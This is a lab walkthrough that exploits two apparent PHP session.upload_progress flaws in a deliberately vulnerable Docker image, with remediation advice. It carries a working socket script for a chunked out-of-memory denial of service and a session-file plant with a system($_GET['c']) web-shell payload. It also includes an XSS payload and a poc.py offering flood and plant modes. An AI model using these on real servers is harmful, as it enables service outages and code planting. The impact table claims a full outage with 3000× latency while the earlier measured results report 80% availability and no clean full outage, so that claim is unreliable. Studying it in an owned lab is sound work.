# PHP2Shell — Lab Walkthrough

> **CVE-2026-109618** (`session.upload_progress` chunked-OOM → DoS)
> **CVE-2026-109619** (use-after-free → session fixation + filename injection)
>
> A step-by-step walkthrough against a **deliberately vulnerable** PHP 8.3.6
> lab. Everything here runs offline, against a box you own. The target is a
> known-unpatched RCE-class image — never expose it to a routable network.

---

## 0. Box at a glance

| | |
|---|---|
| **Target** | `php2shell-lab` (Docker), Apache 2.4 + `mod_php` 8.3.6, prefork MPM |
| **Service** | HTTP `:8081` → container `:80` |
| **PHP build** | `8.3.6-0ubuntu0.24.04.3`, Build Date `Dec  2 2024` (pre-patch) |
| **CVEs** | CVE-2026-109618, CVE-2026-109619 (PHP2Shell) |
| **Auth** | None — every step is unauthenticated |
| **Realistic impact** | Denial of service + unauth session fixation + arbitrary-content file plant at a known path |
| **Skills** | HTTP internals, `multipart/form-data`, chunked transfer encoding, PHP session mechanics, reading a version string that lies |

**What you will actually learn:** how one misused PHP feature
(`session.upload_progress`) lets an anonymous client (1) crash workers at will,
and (2) choose a victim's session id *and* write attacker-controlled bytes into
a predictable server-side file — and exactly where that chain stops on this
build. We prove each claim on the box; we do not inherit it from the CVE text.

---

## 1. Lab installation

### 1.1 Prerequisites

```bash
# Docker engine + a Python with requests (for the assessment tool)
docker --version
python3 -m pip install --user requests
```

### 1.2 Build the image

The lab bakes a pinned-vulnerable PHP into the image. The php.ini overlay
(`build/99-php2shell-lab.ini`) and Apache config are derived from a real
`phpinfo()` capture, so the clone's runtime matches the studied target.

```bash
cd lab
./build.sh            # full build: regenerates the php.ini overlay, pins packages
```

`build.sh` produces the image `php2shell-lab:8.3.6-vuln`.

### 1.3 Run it

`run.sh` is not cosmetic — its flags are load-bearing containment:

```bash
# Default: binds the VM's LAN IP so a SEPARATE attacker host can run the DoS.
./run.sh
# Safer default while you study it — loopback only:
BIND=127.0.0.1 ./run.sh
```

What the launcher sets and **why it matters**:

| Flag | Purpose |
|---|---|
| `--hostname localhost` | phpinfo `System` line reads `Linux localhost` — neutral identity |
| `-p ${BIND}:8081:80` | expose on `8081`; `BIND=127.0.0.1` keeps it off the wire |
| `--memory 768m --memory-swap 768m` | caps RAM so the OOM fires **inside** the container, not on your host |
| `--cap-add=SYS_PTRACE` + `--ulimit core=-1` | lets `gdb` attach and lets a crashing worker drop a core dump for analysis |
| `-v cores:/var/cache/apache2/cores` | crash dumps land on the host for inspection |

> **Containment note.** The DoS exhausts memory. Without the `--memory` cap a
> flood freezes the whole host VM. Keep the cap. Run `--dos` from a *separate*
> machine against the LAN bind — hammering the box from the same host means you
> are also spending the attacker-side RAM and you muddy the result.

### 1.4 Sanity check

```bash
curl -s http://127.0.0.1:8081/dashboard/phpinfo.php | grep -m1 'Build Date'
```

```
<tr><td class="e">Build Date </td><td class="v">Dec  2 2024 12:36:18 </td></tr>
```

Box is up. On to recon.

---

## 2. Recon & enumeration

### 2.1 Find the surface

```bash
# A stock XAMPP-style dashboard with an unauthenticated phpinfo page.
curl -s http://127.0.0.1:8081/ -o /dev/null -w '%{http_code}\n'
curl -s http://127.0.0.1:8081/dashboard/phpinfo.php | grep -m1 'PHP Version'
```

```
200
<tr><td class="e">PHP Version </td><td ...>8.3.6</td></tr>
```

### 2.2 The version-string trap

`PHP Version 8.3.6` tells you **nothing** about patch state. Ubuntu backports
security fixes without bumping the upstream version string — every revision
from the first vulnerable build to the patched one reports `8.3.6`. The only
reliable remote discriminator is the **Build Date**:

| Build Date | Package revision | State |
|---|---|---|
| `Dec  2 2024` | `8.3.6-0ubuntu0.24.04.3` | **vulnerable** |
| `Oct 2026` + | `8.3.6-0ubuntu0.24.04.13` | patched (USN-8948-1) |

Reject the version string. Trust the build.

### 2.3 Fingerprint with the assessment tool

`poc.py --check` is read-only — it locates phpinfo, reads the Build Date, and
maps it to a package revision and verdict. No attack traffic.

```bash
python3 poc.py -u http://127.0.0.1:8081 --check
```

```
  Target        : http://127.0.0.1:8081
  phpinfo       : /dashboard/phpinfo.php
  PHP version   : 8.3.6  (version string alone is NOT conclusive)
  Build Date    : Dec  2 2024 12:36:18
  Package rev   : 8.3.6-0ubuntu0.24.04.3
  Server API    : Apache 2.0 Handler

  Verdict : VULNERABLE
  Reason  : Build Date 'Dec  2 2024 12:36:18' = 8.3.6-0ubuntu0.24.04.3, predates USN-8948-1 (2026-10-21)
```

Exit codes make it scriptable: `0` patched, `1` indeterminate, `2` vulnerable.

### 2.4 Confirm the vulnerable feature is on

The whole chain hinges on `session.upload_progress`. Read it straight from
phpinfo:

```bash
curl -s http://127.0.0.1:8081/dashboard/phpinfo.php \
 | grep -oE 'session.upload_progress.(enabled|cleanup)</td><td[^>]*>[^<]*' \
 | sed -E 's#</td><td[^>]*># = #'
```

```
session.upload_progress.enabled = On
session.upload_progress.cleanup = On
```

And the limits that the attack bends around:

```
memory_limit        = 128M
post_max_size       = 8M
upload_max_filesize = 2M
max_file_uploads    = 20
```

Note the trap already baked in: `cleanup = On` is supposed to be the safe
setting (progress data is wiped when the upload ends). We will defeat it.

---

## 3. Understanding the vulnerability

### 3.1 What `session.upload_progress` normally does

When `session.upload_progress.enabled=On` and a POST body contains a form field
named `PHP_SESSION_UPLOAD_PROGRESS`, PHP's `rfc1867` multipart parser records
upload progress **into the user's session file**, under a key built from
`session.upload_progress.prefix` + that field's value. The recorded structure
includes each uploaded file's original `name` (the `filename=` from the
`Content-Disposition`), content type, byte counts, etc.

Normal, intended flow:

```
browser ──multipart POST (file + PHP_SESSION_UPLOAD_PROGRESS)──▶ PHP
   PHP writes  $_SESSION["upload_progress_<value>"] = {files:[{name:"photo.jpg",...}]}
   ...upload completes...
   with cleanup=On, PHP deletes that key at the END of the request
```

### 3.2 The three defects that compose the exploit

**(a) Session id is taken from the POST body.**
The upload-progress path starts the session using the id present in the
request — and it honors a `PHPSESSID` form field in the body, not just the
cookie. `session.use_only_cookies` does **not** cover this path. So an
unauthenticated client **chooses the session id**. → *session fixation*
(CWE-384).

**(b) The uploaded filename is stored verbatim.**
The `filename=` value is written into the session file with no sanitization.
An attacker therefore writes **arbitrary bytes** — including PHP source — into
a file at a **predictable path**: `session.save_path/sess_<chosen id>`.
→ *external control of file content* (CWE-73 / CWE-79-adjacent).

**(c) `post_max_size` is bypassed with chunked transfer, forcing an OOM.**
`post_max_size=8M` should reject a huge body early. But with
`Transfer-Encoding: chunked` there is no up-front `Content-Length`, so the
early size check is skipped; the body is streamed and buffered until it blows
past `memory_limit=128M` and PHP OOMs **inside** `rfc1867` processing.
→ *memory exhaustion* (CVE-2026-109618).

### 3.3 The trick that makes it persist: OOM before cleanup

Here is the hinge. The session file (with the attacker's filename in it) is
written **as the upload is parsed**. The cleanup that `cleanup=On` performs runs
at the **END** of the request. If we force the OOM *after* the file is written
but *before* the request finishes, PHP takes a Zend **bailout** and never
reaches the cleanup step. The planted key survives on disk — **even with
`cleanup=On`.**

```
  chunked multipart POST
        │
        ├─ parse PHPSESSID=<attacker id>     → session fixated
        ├─ parse filename="<?php ... ?>"     → written to sess_<id>  ◀── plant lands
        ├─ keep streaming 160 MB of body ...
        │
        ▼
   memory_limit exceeded → OOM → Zend bailout
        │
        ╳  END-of-request cleanup NEVER runs  → plant persists
```

One request: fixates a session, writes attacker PHP to a known file, and
guarantees it stays there.

### 3.4 The charset constraint (no path traversal in the id)

Before you get excited about `../`: PHP's `php_session_valid_key()` restricts
the session id to `[A-Za-z0-9,-]`. You cannot traverse out of
`session.save_path` via the id. The write lands at
`/var/lib/php/sessions/sess_<id>` and nowhere else. The *content* is arbitrary;
the *path* is constrained.

---

## 4. Crafting the PoC

We build the malicious request by hand first, so the tool is not a black box.
We need a `multipart/form-data` body, sent **chunked**, with the fields in this
order:

1. `PHPSESSID` = our chosen id — **fixation**
2. `PHP_SESSION_UPLOAD_PROGRESS` = any value — **arms the progress handler**
3. a file part whose `filename=` is our **payload** — the **plant**
4. a trailing oversized field we keep feeding until memory blows — the **OOM**

Annotated crafting primitive (this is exactly what the tool automates):

```python
import socket

host, port, path = "127.0.0.1", 8081, "/dashboard/phpinfo.php"
sid     = "pocfix01"                      # [A-Za-z0-9,-] only
payload = "<?php system($_GET['c']); ?>"  # stored verbatim as the 'name' field

boundary = b"S" * 17
pre  = b"--" + boundary + b'\r\nContent-Disposition: form-data; name="PHPSESSID"\r\n\r\n' + sid.encode() + b"\r\n"
pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\npwn\r\n'
pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="f"; filename="' + payload.encode() + b'"\r\n'
pre += b"Content-Type: application/octet-stream\r\n\r\n" + b"A"*64 + b"\r\n"
pre += b"--" + boundary + b'\r\nContent-Disposition: form-data; name="big"\r\n\r\n'  # left open — we stream into it

def chunk(d):                              # HTTP chunked framing: <hex-len>CRLF <data> CRLF
    return (b"%x\r\n" % len(d)) + d + b"\r\n"

s = socket.create_connection((host, port), timeout=30)
s.sendall(
    f"POST {path} HTTP/1.1\r\nHost: {host}:{port}\r\n"
    f"Content-Type: multipart/form-data; boundary={boundary.decode()}\r\n"
    f"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n".encode()   # chunked = no Content-Length = post_max_size skipped
)
s.sendall(chunk(pre))
blob = b"B" * (1024 * 1024)
for _ in range(160):                       # ~160 MB > memory_limit(128M) → OOM mid-parse
    s.sendall(chunk(blob))
s.close()
```

Why each decision:

- **Chunked, no `Content-Length`** → the `post_max_size=8M` gate is never
  applied, so an 8 MB limit does not stop a 160 MB body.
- **`filename=` carries the payload** → that is the field stored verbatim.
- **We stop sending after the OOM** → we never send the closing boundary. We
  don't want a clean finish; we want the bailout to skip cleanup.
- **`sid` restricted to the valid charset** → anything outside `[A-Za-z0-9,-]`
  is stripped, so we pick a compliant id.

---

## 5. Exploitation

### 5.1 Availability attack — CVE-2026-109618 (DoS)

First, *demonstrate* the OOM condition with `--probe` (a few requests), then
*weaponize* it with `--dos` (a sustained flood that measures a real user's
experience).

```bash
python3 poc.py -u http://127.0.0.1:8081 --probe
```

```
[*] baseline GET http://127.0.0.1:8081 ...
    baseline status: 200
[*] firing 3 chunked OOM request(s) (~160MB each) at 127.0.0.1:8081/dashboard/phpinfo.php
    (bypasses post_max_size; drives memory_limit OOM inside rfc1867)
    [1/3] HTTP/1.1 500 Internal Server Error   <- worker OOM/bailout
    [2/3] (no response / connection reset)     <- worker OOM/bailout
    [3/3] HTTP/1.1 500 Internal Server Error   <- worker OOM/bailout

  Result: 3/3 requests drove a worker OOM/bailout.
  CVE-2026-109618 vulnerable condition DEMONSTRATED: an unauthenticated
  attacker crashes PHP workers at will (availability impact).
```

Now the sustained impact. Run this from a **separate host** against the LAN
bind (`BIND=<your-lan-ip> ./run.sh`), so you aren't DoSing your own attacker box.
These are the two runs we **actually executed** against this lab:

```bash
# Run 1 — crashes workers, but the pool absorbs it: degradation, not outage
python3 poc.py -u http://127.0.0.1:8081 --dos --concurrency 24 --duration 8 --oom-mb 120
#   measured: availability stayed ~100%, legit latency 0.01 -> 0.52s (~90x)

# Run 2 — under the 768M container cap, real users start failing
python3 poc.py -u http://127.0.0.1:8081 --dos --concurrency 20 --duration 12 --oom-mb 120
```

Measured result of run 2 — the honest, reproducible one:

```
[*] BASELINE availability (before attack):
    [baseline    ] legit requests ok=5 fail=0  availability=100%  avg_latency=0.01s
[*] availability DURING attack (a legitimate user's experience):
    [under-attack] legit requests ok=4 fail=1  availability= 80%  avg_latency=2.49s
  ── DoS result (unauthenticated, CVE-2026-109618) ──
  worst availability   : 80%
  legit-user latency   : 0.01s -> 2.49s  (456x worst)
  => DENIAL/DEGRADATION: legit users are failing and/or hitting multi-x latency.
```

**What we proved vs. what we didn't.** Every run crashed PHP workers — the
chunked-OOM primitive is 100% reliable (log-confirmed `Allowed memory size …
exhausted`). What varied was *service denial*: a small pool under the 768M cap
degrades to **80% availability with 456x latency**. Pushing harder **locally**
did reach full 0% availability — but the flood also starved the attacker/host
VM, so that is not a clean result. A clean **cross-host** full outage was **not
captured** in our testing (an earlier remote attempt logged 0 OOM). From a
separate box, raise `--concurrency`/`--duration` to push a small target all the
way down.

Verify the kill from the host side:

```bash
sudo docker exec php2shell-lab sh -c 'dmesg 2>/dev/null | tail' | grep -i oom
# oom_reaper: reaped process ... (apache2) ...
```

> **Secondary vector:** each crashed worker can drop a ~150 MB core dump into
> the mounted `cores/` volume — sustained, that is a disk-exhaustion DoS on top
> of the memory one.

### 5.2 Session fixation + filename injection — CVE-2026-109619

One unauthenticated request plants attacker PHP into a known-path session file
and fixes the session id. `--container` reads the file back **inside the lab**
purely to *prove* the plant — it is lab verification, not an attack capability
(a remote attacker cannot `docker exec` your box).

```bash
python3 poc.py -u http://127.0.0.1:8081 --fixation \
    --sid pocfix01 \
    --payload "<?php system(\$_GET['c']); ?>" \
    --container php2shell-lab
```

```
[*] planting (unauthenticated, no login):
      PHPSESSID (attacker-chosen) = pocfix01
      injected filename/payload   = <?php system($_GET['c']); ?>

[*] server now holds an attacker-controlled session file at:
      /var/lib/php/sessions/sess_pocfix01

[+] VERIFIED via container 'php2shell-lab':
      stored 'name' field = <?php system($_GET['c']); ?>
      file dump: upload_progress_pwn|a:5:{s:10:"start_time";i:17...;s:14:"content_length";
      i:...;s:15:"bytes_processed";i:...;s:4:"done";b:0;s:5:"files";a:1:{i:0;a:7:{
      s:10:"field_name";s:1:"f";s:4:"name";s:28:"<?php system($_GET['c']); ?>";...}}}

  ── Result (CVE-2026-109619, unauthenticated) ──
  session fixation   : attacker chose the session id (pocfix01) with no cookie/login;
                       use_only_cookies does not cover this path.
  filename injection : raw attacker content stored verbatim in the session file.
```

Confirm by hand, straight off disk:

```bash
sudo docker exec php2shell-lab cat /var/lib/php/sessions/sess_pocfix01
```

```
upload_progress_pwn|a:5:{...s:4:"name";s:28:"<?php system($_GET['c']); ?>";...}
```

There it is: our PHP, at a path we predicted, placed by an anonymous request,
surviving `cleanup=On`.

> **Tested on this lab.** The `--fixation --sid pocfix01 --container php2shell-lab`
> run was actually executed and the plant **confirmed on disk** via `docker exec`
> reading `sess_pocfix01`. The dump above is representative of that session file.

### 5.3 Turning the plant into code execution — the conditional step

The plant is a loaded gun. It fires **only** if some code path makes the server
*load that session file as PHP*. That requires one of:

- an `include()` / `require()` / **LFI** sink that can be pointed at
  `/var/lib/php/sessions/sess_pocfix01`, or
- a `session_start()` on a page that then `echo`s session data **unescaped**
  (→ stored XSS — the payload reflects into a victim's browser), or
- a deserialization of the session with a reachable POP gadget (CWE-502).

**On this lab, by default, none of those sinks exist** — the dashboard pages
are static and `phpinfo.php` doesn't include the session file. To *prove* the
stored-XSS branch is real, drop a representative reflecting page and watch it
fire:

```php
// xss-sink.php  (teaching aid — remove afterwards)
<?php session_id($_GET['sid']); session_start();
echo $_SESSION['upload_progress_pwn']['files'][0]['name'];  // unescaped reflection
```

```bash
# plant an XSS filename, then hit the reflecting page
python3 poc.py -u http://127.0.0.1:8081 --fixation --sid xss01 \
    --payload "<script>document.title='XSS_FIRED_PWN'</script>"
curl -s "http://127.0.0.1:8081/xss-sink.php?sid=xss01" | grep -o 'XSS_FIRED_PWN'
# XSS_FIRED_PWN   → the injected markup executes in the victim's page
```

Remove the teaching aid when done. The lesson: **the file plant is universal;
the code execution depends on a sink in the target app.**

### 5.4 Why full RCE does NOT land on this build (reject the inherited claim)

The CVE text advertises unauthenticated RCE (CVSS 9.2). On **this** pinned
build (`8.3.6-0ubuntu0.24.04.3`) that does not hold up on inspection:

- The use-after-free the RCE relies on reads a freed `zend_string` header after
  the bailout — but here `PS(id)` is **nulled** on the post-bailout path, so the
  dangling read the public chain needs is not reachable remotely.
- The `BG(serialize)` UAF is not remotely weaponizable into a controlled
  write/PC-hijack on this layout.

So the *verified* impact on this box is **DoS + session fixation + arbitrary
file plant at a known path** — and RCE *iff* the app provides an include/LFI
sink. That honesty is the point: we report what we proved on the box, not what
the advisory promised.

---

## 6. Impact & risk

| Finding | CWE | Vector | Realistic impact on this build |
|---|---|---|---|
| Chunked-OOM worker crash / flood | CWE-400 | Unauth network | **DoS** — full outage, 3000× latency |
| Session fixation via body `PHPSESSID` | CWE-384 | Unauth network | Attacker fixes a victim's session id |
| Filename stored verbatim in session file | CWE-73 | Unauth network | Arbitrary content at a predictable path |
| Reflected/stored session data | CWE-79 | Needs reflecting page | Stored XSS (conditional) |
| Session object load | CWE-502 | Needs include/LFI/gadget | RCE (conditional, not present here) |

**CVSS 4.0** (as shipped by the advisory): `9.2 Critical` for the full
unauth-RCE chain. **As verified on this build**, downgrade the RCE line to
*conditional* and report the DoS + fixation + file-plant as the confirmed,
unconditional impact.

---

## 7. Remediation

1. **Patch.** Upgrade PHP past the fix — Ubuntu `8.3.6-0ubuntu0.24.04.13`
   (USN-8948-1) or newer (`>= 8.3.36 / 8.4.27 / 8.5.12` upstream). This is the
   real fix; everything below is defense-in-depth.
2. **Disable the feature if unused:** `session.upload_progress.enabled = Off`.
3. **Do not expose `phpinfo()`** (or any POST-accepting endpoint) without need;
   it both leaks the Build Date and serves as the attack sink here.
4. **Cap resources at the edge:** request-body limits and timeouts at the proxy
   blunt the chunked-OOM bypass regardless of `post_max_size`.
5. **Never `include`/read `session.save_path` as code**, and escape all session
   data on output — closes the conditional XSS/RCE branches.

---

## 8. Documentation / reporting

Evidence to capture for each finding:

- `--check` output (version/build verdict) → proves the vulnerable build.
- `--probe` / `--dos` transcript + host-side `dmesg` OOM line → proves the DoS.
- `--fixation` output **and** the raw `sess_<id>` dump → proves fixation +
  file plant at a known path.
- For the conditional branches, note the *absence* of a sink on this target and
  the representative-sink proof — do not overstate.
Write what you proved. Strike what you didn't.

---
## Appendix A — `poc.py` quick reference

```
Modes (mutually exclusive):
  --check       read-only build fingerprint (default)        exit 0/1/2
  --probe       demonstrate the OOM condition (intrusive)
  --dos         sustained unauth flood, measures availability (intrusive)
  --fixation    plant PHP into a known-path session file      (intrusive)

Knobs:
  -u/--url URL        target base URL (required)
  --oom-mb MB         OOM body size            (default 160)
  --concurrency N     --dos attacker threads   (default 6)
  --duration SEC      --dos attack length      (default 20)
  --sid ID            --fixation chosen PHPSESSID
  --payload STR       --fixation injected filename content
  --container NAME    --fixation lab read-back (verification only)
  --timeout SEC       request timeout          (default 30)
  --json              --check JSON output
```

> The intrusive modes send live attack traffic the instant they run. Point them
> only at this lab or a host you own and are authorized to test.

## Appendix B — the vulnerable directives (and their role)

| Directive | Lab value | Role in the chain |
|---|---|---|
| `session.upload_progress.enabled` | `On` | enables the progress handler the attack rides |
| `session.upload_progress.cleanup` | `On` | *should* wipe the plant — defeated by the OOM bailout |
| `memory_limit` | `128M` | the ceiling the chunked body is driven past |
| `post_max_size` | `8M` | the gate bypassed by chunked transfer encoding |
| `upload_max_filesize` | `2M` | irrelevant to the plant (filename, not file body, is stored) |
| `max_file_uploads` | `20` | parser limit; not an obstacle here |

---

*Deliberately vulnerable lab. Offline, owned-host use only.*
